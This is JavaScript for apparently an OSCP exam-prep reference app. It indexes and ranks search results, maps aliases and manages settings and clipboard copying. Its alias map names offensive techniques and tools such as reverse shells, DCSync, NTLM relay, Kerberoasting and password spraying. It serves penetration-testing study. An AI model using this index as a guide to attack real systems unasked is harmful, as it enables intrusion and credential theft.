window.__OSCP_CORE_STAGE__='base';

/* V19 has one search source: the reference the operator can actually see.
   Rebuild from the live DOM so text cannot drift from a hidden blob. */
function buildSearchItems(){
 const items=[],seen=new Set();
 for(const node of document.querySelectorAll('#referenceRoot details[id],#referenceRoot h2[id],#referenceRoot h3[id],#referenceRoot h4[id]')){
  if(seen.has(node.id))continue;seen.add(node.id);
  const summary=node.firstElementChild?.tagName==='SUMMARY'?node.firstElementChild:null;
  const heading=!summary&&/^H[2-4]$/.test(node.tagName||'');
  let context=[node];
  if(heading){
   let cur=node.nextElementSibling;
   while(cur&&!/^H[2-4]$/.test(cur.tagName||'')&&!cur.matches?.('details[id]')){context.push(cur);cur=cur.nextElementSibling}
  }
  const text=context.map(x=>x.textContent||'').join('\n').trim();
  /* 19 Dec 2026 reference phase: result path (ancestor sections) + first
     command preview, read from the same live DOM nodes. */
  const pathParts=[];for(let p=node.parentElement;p&&p.id!=='referenceRoot';p=p.parentElement){if(p.tagName==='DETAILS'&&p.id){const s=p.querySelector(':scope > summary')?.textContent?.replace(/\s+/g,' ').trim();if(s)pathParts.unshift(s)}}
  let firstCmd='';for(const c of context){const pre=c.matches?.('pre')?c:c.querySelector?.('pre');if(pre){firstCmd=(pre.textContent||'').split('\n').map(x=>x.trim()).find(x=>x&&!x.startsWith('#'))||'';if(firstCmd)break}}
  /* 21 Dec 2026 (user: dono search combine karo, result ke side me label
     dikhao ki kahan se aaya): every item carries a short source label. */
  const source=['ref-22-online-resources','ref-22-1-offsec-official-rules','ref-22-8-five-resource-emergency-shortlist','ref-22-11-general-references','ref-22-7-local-first-lookup','ref-22-12-category-index'].includes(node.id)?'Online Resources':'Reference'; /* 26 Dec 2026: category resources moved into their chapters, so only chapter-20 sections label Online Resources; moved ref-22 anchors keep working but label Reference. */
  const phase=window.OSCP_REF_ORDER?.PHASES?.[window.OSCP_REF_ORDER.phaseOf(node.id)]||'';
  items.push({
   title:(summary?.textContent||node.textContent||node.id).trim(),
   anchor:node.id,
   tags:[...new Set([...text.matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))],
   text,
   source,
   path:[source,phase,...pathParts].filter(Boolean).join(' › '),
   cmd:firstCmd.slice(0,160),
   kind:'detail'
  });
 }
 /* 23 Dec 2026 search audit: Online Resources rows (tr[id^=res-]) were not
    indexed individually — searching "lolbas"/"wadcoms"/"pygpoabuse" landed
    on the whole 20.x section title, not the row. Index each row. */
 for(const row of document.querySelectorAll('#referenceRoot tr[id^="res-"]')){
  if(seen.has(row.id))continue;seen.add(row.id);
  const name=(row.querySelector('strong')?.textContent||row.id).trim();
  const text=(row.textContent||'').replace(/\s+/g,' ').trim();
  const sec=row.closest('details[id]');const onlineSec=sec&&['ref-22-11-general-references'].includes(sec.id);const secTitle=sec?.querySelector(':scope > summary')?.textContent?.replace(/\s+/g,' ').trim()||'';items.push({title:name,anchor:row.id,tags:[],text,source:onlineSec?'Online Resources':'Reference',path:(onlineSec?'Online Resources':'Reference')+(secTitle?' › '+secTitle:''),cmd:'',kind:'detail'});
 }
 /* #459/#503: methodology/desks are static template sections outside
   #referenceRoot, never indexed; add one search item per section + heading,
   routed by view (not by reference anchor). */
 const viewSections=[
  ['methodologyView','Best OSCP Methodology','Methodology'],
  ['privescUnifiedView','Privilege Escalation — One Place','Privilege Escalation'],
  ['adHubView','Active Directory — One Place','AD Hub'],
  ['serviceRouterView','Service Router','Service Router'],
  /* 24 Dec 2026 recovery audit (D1): the ACL walkthrough label was
     keyword-stuffed, so it outranked the exact Best Tools card for
     pygpoabuse/sharpgpoabuse/bloodhound. Clean title; the edge/tool
     keywords move to the item body (4th field) so the walkthrough
     stays findable by edge name without winning exact-name queries. */
  ['bloodhoundAclView','BloodHound ACL abuse — every edge','BloodHound ACL','WriteDacl GenericAll GenericWrite Owns AddMember ForceChangePassword GPO abuse pyGPOAbuse SharpGPOAbuse group policy scheduled task'],
  ['adCommandsQuickRefView','AD Commands quick reference','AD Commands'],
  ['adMindmapView','AD Mindmap — attack graph','AD Mindmap','mindmap graph orange cyberdefense attack path branches'],
  ['toolArsenalView','Best Tools','Best Tools'],['workspaceView','Workspace per-target','Workspace'],
  ['reportsView','Evidence and Report','Evidence & Report'],['credentialsView','Credentials Matrix','Credentials'],
  ['debtView','Credentials untested debt','Credentials'],['vaultView','Evidence list','Evidence list'],
  ['clockView','Exam Clock','Exam Clock'],['settingsView','Settings placeholders','Settings'],
  ['sessionView','Session backup export import','Session'],['journalView','Command Journal','Journal'],
  ['intakeView','Scan Intake','Scan Intake'],['analyzerView','Output Analyzer','Output Analyzer'],
  ['guardView','Scope and Rule Guard','Rule Guard'],['submissionView','Submission Gate','Submission'],
  ['revertView','Revert and Incidents','Revert'],['searchView','Search','Search']
 ];
 const tagOf=txt=>[...new Set([...(txt||'').matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))];
 for(const [viewId,label,source,keywords] of viewSections){
  const sec=document.getElementById(viewId);if(!sec)continue;
  const full=((sec.textContent||'').replace(/\s+/g,' ').trim()+' '+(keywords||'')).trim();
  if(full)items.push({title:label,anchor:viewId,view:viewId,tags:[...tagOf(full),...label.toLowerCase().split(/\s+/)],text:full,source:source||label,path:source||label,kind:'view'});
  for(const h of sec.querySelectorAll('h2,h3')){
   if(h.closest('#toolGrid'))continue; /* tool cards get dedicated items below */
   const t=(h.textContent||'').trim();if(!t)continue;
   const ctx=(h.closest('div,section,article,details')?.textContent||t).replace(/\s+/g,' ').trim().slice(0,2000);
   items.push({title:t,anchor:h.id||viewId,view:viewId,tags:tagOf(ctx),text:ctx,source:source||label,path:source||label,kind:'view'});
  }
 }
 /* 24 Dec 2026 batch 2: the two AD references live in srcdoc iframes, so
    their sections were invisible to search (one whole-view item each) —
    AllExtendedRights / ReadGMSAPassword / faketime returned nothing
    useful. Index leaf sections only from the live iframe document
    (DOMParser over the srcdoc as fallback before first load), wrappers
    skipped. Typed cfg values are scrubbed to placeholders first: a
    password typed into the AD page must never surface in a snippet. */
 for(const [viewId,source,leafSel] of [
  ['bloodhoundAclView','BloodHound ACL','#whatnow,.edge[id],section.objsec.direct[id],#gotchas,#findeverything'],
  ['adCommandsQuickRefView','AD Commands','section[id^="s-"]']
 ]){
  try{
   const frame=document.getElementById(viewId)?.querySelector('iframe');if(!frame)continue;
   let doc=null;
   try{doc=frame.contentDocument;if(doc&&!doc.querySelector(leafSel))doc=null}catch(_){doc=null}
   if(!doc&&frame.getAttribute('srcdoc'))doc=new DOMParser().parseFromString(frame.getAttribute('srcdoc'),'text/html');
   if(!doc)continue;
   const scrubs=[...doc.querySelectorAll('input')].map(i=>[String(i.value||''),i.dataset?.var?'$'+i.dataset.var:'$CFG'])
    .filter(([v])=>v.trim().length>=3).sort((a,b)=>b[0].length-a[0].length);
   const scrub=txt=>{let out=String(txt||'');for(const [v,ph] of scrubs)out=out.split(v).join(ph);return out};
   for(const el of doc.querySelectorAll(leafSel)){
    if(!el.id||seen.has(viewId+':'+el.id))continue;seen.add(viewId+':'+el.id);
    const clone=el.cloneNode(true);clone.querySelectorAll('script,style').forEach(n=>n.remove());
    let text=clone.textContent||'';
    if(/^H[1-3]$/.test(el.tagName)){let cur=el.nextElementSibling;while(cur&&!/^H[1-2]$/.test(cur.tagName)){const c=cur.cloneNode(true);c.querySelectorAll?.('script,style').forEach(n=>n.remove());text+='\n'+(c.textContent||'');cur=cur.nextElementSibling}}
    text=scrub(text).replace(/\s+/g,' ').trim().slice(0,8000);
    const heading=scrub((el.matches('h1,h2,h3')?el.textContent:el.querySelector('h2,h3,.h')?.textContent)||el.id).replace(/\s+/g,' ').trim();
    const tab=el.closest('#tab-windows')?'Windows · ':el.closest('#tab-kali')?'Kali · ':'';
    const pre=clone.querySelector('pre');
    const cmd=pre?scrub(pre.textContent||'').split('\n').map(x=>x.trim()).find(x=>x&&!x.startsWith('#'))||'':'';
    items.push({title:tab+heading,anchor:el.id,view:viewId,tags:tagOf(text),text,source,path:source,cmd:cmd.slice(0,160),kind:'ad-section'});
   }
  }catch(_){}
 }
 /* 21 Dec 2026 (user: exam time par tool ka naam yaad nahi rahega):
    one global-search item per Best Tools card, situation aliases as tags,
    so "share passwords" / "ipv6 relay" finds the tool without its name.
    Conditional cards are not in the rendered grid by default, so index
    from the data (base arsenal + 2026 additions), not the DOM. */
 try{
  const tools=new Map();
  if(typeof TOOL_ARSENAL!=='undefined')for(const x of TOOL_ARSENAL)tools.set(x.id,x);
  for(const x of (window.OSCP_TOOLING_2026_CORE?.ADDITIONS||[]))if(!tools.has(x.id))tools.set(x.id,x);
  for(const x of tools.values())items.push({
   title:x.name,
   anchor:'tool-'+x.id,
   view:'toolArsenalView',
   tags:[...(x.find||[]),x.category],
   text:[x.trigger,(x.find||[]).join(' '),x.fallback,x.category,x.tier].join(' '),
   source:'Best Tools',
   path:'Best Tools › '+x.category,
   cmd:String(x.command||'').split('\n')[0].slice(0,160),
   kind:'tool'
  });
 }catch(_){}
 return items;
}
let SEARCH_ITEMS=[];
let SEARCH_ITEMS_READY=false;
function ensureSearchItems(){
 if(!window.OSCP_REFERENCE_READY){window.OSCP_REFERENCE?.start?.();return SEARCH_ITEMS;}
 if(!SEARCH_ITEMS_READY){SEARCH_ITEMS=buildSearchItems();SEARCH_ITEMS_READY=true;window.OSCP_SEARCH_INDEX_READY=true;}
 return SEARCH_ITEMS;
}
window.OSCP_SEARCH_INDEX={ensure:ensureSearchItems,ready:()=>SEARCH_ITEMS_READY,count:()=>SEARCH_ITEMS.length};
/* Batch 2: a lazy AD iframe that loads after the index was built (from
   the srcdoc fallback) invalidates it, so the next search re-reads the
   live document with its generated commands. */
document.querySelectorAll('#bloodhoundAclView iframe,#adCommandsQuickRefView iframe').forEach(f=>f.addEventListener('load',()=>{SEARCH_ITEMS_READY=false;window.OSCP_SEARCH_INDEX_READY=false}));
/* 21 Dec 2026 (user: "dono search ko combine kar do, ek hi search ke andar
   sab kuch search ho jana chahiye, result ke side me label dikhao"):
   ONE combined index — Full Reference sections, Best Tools cards, Online
   Resources and the other views — shared by the top search and the
   Full Reference index filter. Each item carries `source`. */
function openSearchItem(anchor,view){
 if(String(anchor).startsWith('tool-')){
  const id=String(anchor).slice(5);
  const t=[...(typeof TOOL_ARSENAL!=='undefined'?TOOL_ARSENAL:[]),...(window.OSCP_TOOLING_2026_CORE?.ADDITIONS||[])].find(x=>x.id===id);
  switchView('toolArsenalView');
  const sc=$('#toolScope'),ts=$('#toolSearch');
  if(sc)sc.value='all';if(ts&&t)ts.value=t.name;
  if(typeof renderToolArsenal==='function')renderToolArsenal();
  const card=document.getElementById('toolCard-'+id);
  if(card){const d=card.querySelector('details.cardDetail');if(d)d.open=true;card.classList.add('searchLanded','highlight');setTimeout(()=>card.classList.remove('highlight'),1800);card.scrollIntoView({block:'start'});setTimeout(()=>card.scrollIntoView({block:'start'}),120)}
  return;
 }
 if(view&&(view==='bloodhoundAclView'||view==='adCommandsQuickRefView')&&anchor&&anchor!==view){switchView(view,{anchor});return}
 if(view){switchView(view);const el=document.getElementById(anchor);if(el&&anchor!==view){el.classList.add('highlight');setTimeout(()=>el.classList.remove('highlight'),1800);el.scrollIntoView({block:'start'});setTimeout(()=>el.scrollIntoView({block:'start'}),120)}return}
 openRef(anchor);
}
/* 24 Dec 2026 broken-things audit: exam-critical queries led with the
   wrong hit (print nightmare -> WhatWeb, john -> Hashcat, smb -> error
   card). Alias targets + source weight fix the top hit; relevance still
   decides everything else.
   24 Dec 2026 recovery audit (D1): alias predicates that matched any
   section mentioning the term tied at +500 and the shortest title won
   (print nightmare -> 4.9 RPC, not 11.16). Pin those to the canonical
   section anchor. An exact tool name now lands on its Best Tools card
   first (pygpoabuse/sharpgpoabuse/bloodhound/feroxbuster/...), and the
   tool situation-tag bonus lives here so the global search UI and the
   combined search rank identically (they diverged: gpo abuse). */
function searchBoost(x,clean){
 const q=String(clean||'').toLowerCase().trim(),t=String(x.title||'').toLowerCase(),a=String(x.anchor||''),body=String(x.text||'').toLowerCase(),ref=x.source==='Reference';
 if(!q)return 0; /* empty query: startsWith('') must not boost every item */
 let b=0;
 if(x.source==='Online Resources')b-=15;
 if(x.kind==='view')b-=10;
 if(a==='ref-0-table-of-contents')b-=50; /* TOC must not top typo/generic queries */
 if(x.kind==='tool'){
  const tags=(x.tags||[]).map(s=>String(s).toLowerCase());
  if(tags.includes(q))b+=300;else if(tags.some(s=>s.includes(q)))b+=150;
  /* Exact tool name: id match, or title starts with the query at a word
     boundary ("pyGPOAbuse (GPO abuse...)", "BloodHound CE + collector",
     "John + *2john") — never a prefix of a longer name (smb != smbclient). */
  if(a==='tool-'+q||(t.startsWith(q)&&/[\s(+]/.test(t.charAt(q.length))))b+=400;
 }
 const alias={
  'printnightmare':()=>a==='ref-13-12-kernel-driver-cve-triage','print nightmare':()=>a==='ref-13-12-kernel-driver-cve-triage',
  'john':()=>a==='tool-john','smb':()=>/^4\.6 smb/.test(t),
  'upload bypass':()=>/^6\.4 file upload/.test(t),
  'bloodhound':()=>a==='tool-bloodhound',
  'mindmap':()=>a==='adMindmapView','ad mindmap':()=>a==='adMindmapView','attack graph':()=>a==='adMindmapView',
  'sharphound':()=>a==='ref-9-5-bloodhound-complete-workflow',
  'kerberoast':()=>a==='ref-9-4-kerberos-attacks',
  'sedebug':()=>a==='ref-13-7-windows-privileges-don-t-stop-at-seimpersonate','seimpersonate':()=>/seimpersonate/.test(t),
  'gpo abuse':()=>a==='tool-pygpoabuse',
  'laps':()=>/laps/.test(t),
  'privesc':()=>/decision tree|attack trees|one place/.test(t),
  /* 24 Dec 2026 next-layer audit: canonical top hits. */
  'genericwrite':()=>a==='ref-9-10-acl-dacl-abuse','genericall':()=>a==='ref-9-10-acl-dacl-abuse',
  'rbcd':()=>a==='ref-9-8-acl-delegation-machine-account-methodology',
  'port forwarding':()=>a==='ref-14-lateral-movement-pivoting','port forward':()=>a==='ref-14-lateral-movement-pivoting',
  'reverse shell':()=>a==='ref-6-9b-php-reverse-shells',
  'winrm':()=>a==='tool-evil-winrm',
  'lockout':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'dir busting':()=>a==='ref-6-1-web-pentest-methodology-full-checklist','directory busting':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'file upload':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  'scheduled task':()=>a==='ref-13-3-scheduled-tasks-autoruns','scheduled tasks':()=>a==='ref-13-3-scheduled-tasks-autoruns',
  'crackmapexec':()=>a==='tool-nxc','cme':()=>a==='tool-nxc',
  'clock skew':()=>a==='ref-9-4-kerberos-attacks',
  'tomcat manager':()=>a==='ref-6-10-application-server-attacks','tomcat':()=>a==='ref-6-10-application-server-attacks',
  /* 2 Jan 2027 owner add: get-desc-users (AD 7.2 canonical, port 4.7 copy),
     DnsAdmins technique (7.9), WebDAV/cadaver (6.4). */
  'get-desc-users':()=>a==='ref-9-2-unauthenticated-enumeration',
  'user description password':()=>a==='ref-9-2-unauthenticated-enumeration',
  'description password':()=>a==='ref-9-2-unauthenticated-enumeration',
  'ldap description':()=>a==='ref-9-2-unauthenticated-enumeration',
  'description me password':()=>a==='ref-9-2-unauthenticated-enumeration',
  'dnsadmins':()=>a==='ref-9-10-acl-dacl-abuse','dnscmd':()=>a==='ref-9-10-acl-dacl-abuse',
  'serverlevelplugindll':()=>a==='ref-9-10-acl-dacl-abuse',
  'cadaver':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  'webdav':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  'davtest':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  'nemesiis':()=>a==='ref-6-10-1-nemesiis-iis-aspnet-rce','cve-2026-142748':()=>a==='ref-6-10-1-nemesiis-iis-aspnet-rce','iis rce':()=>a==='ref-6-10-1-nemesiis-iis-aspnet-rce','asp.net rce':()=>a==='ref-6-10-1-nemesiis-iis-aspnet-rce',
  'graphql':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'log4j':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common','log4shell':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common',
  'nopac':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common',
  'service account':()=>a==='ref-9-4-kerberos-attacks',
  'add user to group':()=>a==='ref-9-10-acl-dacl-abuse','addmember':()=>a==='ref-9-10-acl-dacl-abuse',
  'spooler':()=>a==='ref-9-0b-ad-ten-case-sanity-map','printspooler':()=>a==='ref-9-0b-ad-ten-case-sanity-map','spoolsample':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'ntlmrelayx':()=>a==='ref-9-0b-ad-ten-case-sanity-map','ntlm relay':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'spring4shell':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common',
  'proxylogon':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common',
  'hivenightmare':()=>a==='ref-13-6-dpapi-credential-stores','serioussam':()=>a==='ref-13-6-dpapi-credential-stores',
  'pickle':()=>a==='ref-6-12-deserialization',
  'svn':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'rsync 873':()=>a==='ref-4-19-other-notable-services','rsync':()=>a==='ref-4-19-other-notable-services','873':()=>a==='ref-4-19-other-notable-services',
  'kubernetes 6443':()=>a==='ref-4-19-other-notable-services','kubernetes':()=>a==='ref-4-19-other-notable-services','6443':()=>a==='ref-4-19-other-notable-services',
  'telnet':()=>a==='ref-4-19-other-notable-services','telnet 23':()=>a==='ref-4-19-other-notable-services',
  /* 25 Dec 2026 fresh backlog (385-query audit): policy before spray —
     spray/brute phrases land on the lockout/policy gate (sanity map),
     never on Kerbrute/Hydra. Exact tool names (kerbrute, hydra) still
     top their own card via the exact-name boost above. */
  'password spray':()=>a==='ref-9-0b-ad-ten-case-sanity-map','spray':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'password spraying':()=>a==='ref-9-0b-ad-ten-case-sanity-map','spraying':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'credential spray':()=>a==='ref-9-0b-ad-ten-case-sanity-map','brute force':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'brute-force':()=>a==='ref-9-0b-ad-ten-case-sanity-map','bruteforce':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  'password policy':()=>a==='ref-9-0b-ad-ten-case-sanity-map',
  /* Technique phrases beat tool cards that merely mention them. */
  'asrep':()=>a==='ref-9-4-kerberos-attacks','as-rep':()=>a==='ref-9-4-kerberos-attacks',
  'as-rep roasting':()=>a==='ref-9-4-kerberos-attacks','asrep roasting':()=>a==='ref-9-4-kerberos-attacks',
  'kerberoasting':()=>a==='ref-9-4-kerberos-attacks',
  'golden ticket':()=>a==='ref-9-4-kerberos-attacks','silver ticket':()=>a==='ref-9-4-kerberos-attacks',
  'constrained delegation':()=>a==='ref-9-8-acl-delegation-machine-account-methodology',
  'unconstrained delegation':()=>a==='ref-9-8-acl-delegation-machine-account-methodology',
  'delegation':()=>a==='ref-9-8-acl-delegation-machine-account-methodology',
  'dcsync':()=>a==='d-dcsync'||a==='ref-9-0a-1-secretsdump-credential-extraction-gate',
  'shadow credentials':()=>a==='u-gw'||/shadow credential/.test(t),'shadow creds':()=>a==='u-gw'||/shadow credential/.test(t),
  'sudo':()=>a==='ref-12-13-sudo-configuration-escapes-cves',
  'suid':()=>a==='ref-12-14-suid-sgid-binaries',
  'capabilities':()=>a==='ref-12-18-linux-capabilities',
  'vhost':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'subdomain':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'lfi':()=>a==='ref-6-3-lfi-rfi-full-exploitation-chain',
  'path traversal':()=>a==='ref-6-3-lfi-rfi-full-exploitation-chain',
  'local file inclusion':()=>a==='ref-6-3-lfi-rfi-full-exploitation-chain',
  'cron':()=>a==='ref-12-16-cron-timers-scheduled-jobs',
  'esc8':()=>a==='ref-9-7-ad-cs-esc1-esc17-decision-tree',
  'gmsa':()=>a==='ref-9-6a-v16-impacket-013-ad-helpers',
  'zerologon':()=>a==='ref-7-2-cve-quick-reference-oscp-most-common',
  'backup file':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'backup files':()=>a==='ref-6-1-web-pentest-methodology-full-checklist',
  'default credentials':()=>a==='ref-7-1-quick-win-priority-checklist',
  'default credential':()=>a==='ref-7-1-quick-win-priority-checklist',
  'oauth':()=>a==='ref-6-8-authentication-bypasses',
  'xpath injection':()=>a==='ref-6-8-authentication-bypasses',
  'webshell':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  'web shell':()=>a==='ref-6-4-file-upload-every-bypass-technique',
  /* Nuclei: no card by design — surface the mass-scanner rule. */
  'nuclei':()=>a==='ref-2026-exam-rules-read-before-using-any-tool',
  'ssh':()=>a==='tool-ssh',
  /* Bare generics land on the chapter/decision anchor, not a random tool. */
  'web':()=>a==='ref-6-web-application-attacks',
  'enumeration':()=>a==='ref-4-service-enumeration-every-port',
  'linux':()=>a==='ref-post-shell-enumeration',
  'windows':()=>a==='ref-post-shell-windows',
  'group':()=>a==='ref-9-10-acl-dacl-abuse',
  'admin':()=>a==='ref-9-9-domain-compromise-final-steps',
  'service':()=>a==='ref-4-service-enumeration-every-port',
  'cve':()=>a==='ref-5-vulnerability-identification',
  'exploit':()=>a==='ref-7-exploitation-initial-access',
  'foothold':()=>a==='ref-7-1-quick-win-priority-checklist',
  'password':()=>a==='ref-8-password-attacks-credential-abuse',
  'cracking':()=>a==='ref-8-2-offline-hash-cracking-complete-reference',
  /* Numeric ports land on their port section (4.19 for the long tail). */
  '21':()=>a==='ref-4-1-ftp-port-21','22':()=>a==='ref-4-2-ssh-port-22','23':()=>a==='ref-4-19-other-notable-services',
  '25':()=>a==='ref-4-3-smtp-port-25-465-587','465':()=>a==='ref-4-3-smtp-port-25-465-587','587':()=>a==='ref-4-3-smtp-port-25-465-587',
  '53':()=>a==='ref-4-4-dns-port-53','80':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888',
  '443':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888','8080':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888',
  '8443':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888','8000':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888',
  '8888':()=>a==='ref-4-5-http-https-ports-80-443-8080-8443-8000-8888',
  '139':()=>a==='ref-4-6-smb-ports-139-445','445':()=>a==='ref-4-6-smb-ports-139-445',
  '389':()=>a==='ref-4-7-ldap-ports-389-636-3268-3269','636':()=>a==='ref-4-7-ldap-ports-389-636-3268-3269',
  '3268':()=>a==='ref-4-7-ldap-ports-389-636-3268-3269','3269':()=>a==='ref-4-7-ldap-ports-389-636-3268-3269',
  '88':()=>a==='ref-9-2-unauthenticated-enumeration',
  '2049':()=>a==='ref-4-8-nfs-port-2049','111':()=>a==='ref-4-9-rpc-ports-111-135','135':()=>a==='ref-4-9-rpc-ports-111-135',
  '161':()=>a==='ref-4-10-snmp-port-161-udp','3306':()=>a==='ref-4-11-mysql-port-3306','1433':()=>a==='ref-4-12-mssql-port-1433',
  '3389':()=>a==='ref-4-13-rdp-port-3389','5985':()=>a==='ref-4-14-winrm-ports-5985-5986','5986':()=>a==='ref-4-14-winrm-ports-5985-5986',
  '6379':()=>a==='ref-4-15-redis-port-6379','1521':()=>a==='ref-4-16-oracle-tns-port-1521','27017':()=>a==='ref-4-17-mongodb-port-27017',
  '5900':()=>a==='ref-4-18-vnc-ports-5900-5909',
  '69':()=>a==='ref-4-19-other-notable-services','110':()=>a==='ref-4-19-other-notable-services',
  '143':()=>a==='ref-4-19-other-notable-services','993':()=>a==='ref-4-19-other-notable-services',
  '995':()=>a==='ref-4-19-other-notable-services','500':()=>a==='ref-4-19-other-notable-services',
  '631':()=>a==='ref-4-19-other-notable-services','1099':()=>a==='ref-4-19-other-notable-services',
  '3128':()=>a==='ref-4-19-other-notable-services','6667':()=>a==='ref-4-19-other-notable-services',
  '8009':()=>a==='ref-4-19-other-notable-services','9042':()=>a==='ref-4-19-other-notable-services',
  '9200':()=>a==='ref-4-19-other-notable-services','11211':()=>a==='ref-4-19-other-notable-services'
 };
 /* Error-decoder headings (Cockpit C10) must not outrank the technique
    section for a plain technique query; an explicit error/tag query
    still finds them first via the exact-tag boost below. */
 if(/^(ref-reverse-shell|ref-winrm|kerberos-heading)$/.test(a)&&!/error|\[/.test(q))b-=160;
 /* Exact [XX:YY] tag: the section carrying that exact tag is #1. */
 if(/^\[[a-z0-9:_.-]+\]$/.test(q)&&(x.tags||[]).some(tag=>String(tag).toLowerCase()===q))b+=/\d+\.\d/.test(t)?600:150; /* exact-tag section (numbered) beats chapter/tag-index headings that merely contain it */
 if(alias[q]&&alias[q]())b+=1000; /* pin = canonical landing; must outrank tool situation boost + alias fuzzy pile-up */
 if(t===q)b+=200; else if(t.startsWith(q))b+=60;
 return b;
}
/* 25 Dec 2026 relevance floor: pins (+500) and exact tool names always
   pass; everything else needs real evidence (search-core isRelevant).
   Below the floor there are no results — did-you-mean instead of junk. */
function searchRelevant(x,clean,boost){
 if((boost===undefined?searchBoost(x,clean):boost)>=400)return true;
 const core=window.OSCP_SEARCH_CORE;
 return core?.isRelevant?core.isRelevant(x,clean):true;
}
window.OSCP_SEARCH_RELEVANT=searchRelevant;
window.OSCP_COMBINED_SEARCH={
 search(q,limit){
  const clean=String(q||'').trim();if(!clean)return[];
  return ensureSearchItems().map(x=>{const b=searchBoost(x,clean);return{...x,score:fuzzyScore(x,clean)+b,_boost:b}}).filter(x=>x.score>0&&searchRelevant(x,clean,x._boost))
   .sort((a,b)=>b.score-a.score||a.title.length-b.title.length).slice(0,limit||8);
 },
 open:openSearchItem
};
/* R2-442: the reference hydrates in chunks; rebuild the search index once,
   150 ms after the LAST ready event, instead of a full DOM walk per chunk. */
let __refReadyT=null;
document.addEventListener('oscp-reference-ready',()=>{clearTimeout(__refReadyT);__refReadyT=setTimeout(()=>{SEARCH_ITEMS_READY=false;window.OSCP_SEARCH_INDEX_READY=false;const q=document.getElementById('globalSearch')?.value.trim();if(q)renderSearch(q)},150)});

const STORE='oscp_v16_';
const defaultSettings={TARGET:'',LHOST:'',LPORT:'4444',DOMAIN:'',DC:'',DC_IP:'',USERNAME:'',PASSWORD:''};
let settings={...defaultSettings,...safeStoredRecord(STORE+'settings',{})};
settings.PASSWORD=''; // always session-only
let persistSecrets=safeStoreGet(STORE+'persistSecrets','0')==='1';
let sessionSecrets={};
let sessionOnlyTargetIds=new Set(); // Roast #477 (2 Dec 2026): target ids whose secrets came from a legacy (v6-v12) migration in this boot — session-only until the user edits the creds field. saveTargets() must not re-persist them from sessionSecrets just because persistSecrets is on.
let targets=safeStoredArray(STORE+'targets');
/* R2-500: one shared sleep-compensation threshold for both timers (the
   Stuck timer uses the same helper with a fallback if core loads late). */
window.OSCP_SLEEP_GAP_MS=60000;
window.oscpSleepShift=function(nowMs,lastTick){return(lastTick&&nowMs-lastTick>window.OSCP_SLEEP_GAP_MS)?nowMs-lastTick:0};

const $=s=>document.querySelector(s), $$=s=>[...document.querySelectorAll(s)];
let toastTimer=0;
document.addEventListener('keydown',e=>{if(e.key==='Escape'){const t=$('#toast');if(t&&t.classList.contains('show'))hideToast()}});/* toastEscDismiss */
let __printOpened=[];window.addEventListener('beforeprint',()=>{__printOpened=[...document.querySelectorAll('details:not([open])')];__printOpened.forEach(d=>d.open=true)});window.addEventListener('afterprint',()=>{__printOpened.forEach(d=>d.open=false);__printOpened=[]});
function hideToast(){const t=$('#toast');if(!t)return;clearTimeout(toastTimer);t.classList.remove('show','toastWarn');const a=$('#toastAction'),d=$('#toastDismiss');if(a)a.hidden=true;if(d)d.hidden=true}
/* Design audit (shell #106-#109): the backup reminder is a warning, not a
   success — it gets warn semantics (toastWarn class, role=alert, ⚠ icon),
   an "Export now" action that opens the Session view, and a dismiss button,
   instead of plain text the user can neither act on nor silence. Every other
   toast keeps the old behaviour and timing; the warn toast stays 20s so the
   action is actually reachable. */
function toast(s){const t=$('#toast');if(!t)return;const msg=String(s),warn=/^Backup reminder:/.test(msg);const text=t.querySelector('.toastText');if(text)text.textContent=msg;else t.textContent=msg;const icon=t.querySelector('.toastIcon');if(icon)icon.textContent=warn?'!':'';t.classList.toggle('toastWarn',warn);t.setAttribute('role',warn?'alert':'status');t.setAttribute('aria-live',warn?'assertive':'polite');const a=$('#toastAction'),d=$('#toastDismiss');if(a)a.hidden=!warn;if(d)d.hidden=false;t.classList.add('show');clearTimeout(toastTimer);toastTimer=setTimeout(hideToast,warn?20000:Math.min(8000,Math.max(1500,msg.length*60)))}
if(window.__OSCP_CORRUPT_STORAGE__.length)setTimeout(()=>toast(`Recovered from ${window.__OSCP_CORRUPT_STORAGE__.length} malformed saved-state entr${window.__OSCP_CORRUPT_STORAGE__.length===1?'y':'ies'} — app started with safe defaults. See Session diagnostics for details.`),1500);
async function copyText(s){s=String(s??'');if(!s)return false;try{if(navigator.clipboard&&navigator.clipboard.writeText){await navigator.clipboard.writeText(s);return true}}catch(e){}try{const ta=document.createElement('textarea');ta.value=s;ta.setAttribute('readonly','');ta.style.position='fixed';ta.style.top='0';ta.style.left='-9999px';ta.style.opacity='0';document.body.appendChild(ta);ta.focus();ta.select();try{ta.setSelectionRange(0,s.length)}catch(e){}const ok=document.execCommand('copy');ta.remove();return ok}catch(e){return false}}
/* R2 #885 (2 Dec 2026): a toast alone is not proof a copy worked — a missed
   or overwritten toast looks like success (the Bank pattern, exam-bank.js
   copyCommand #727, writes the failure into a persistent node too).
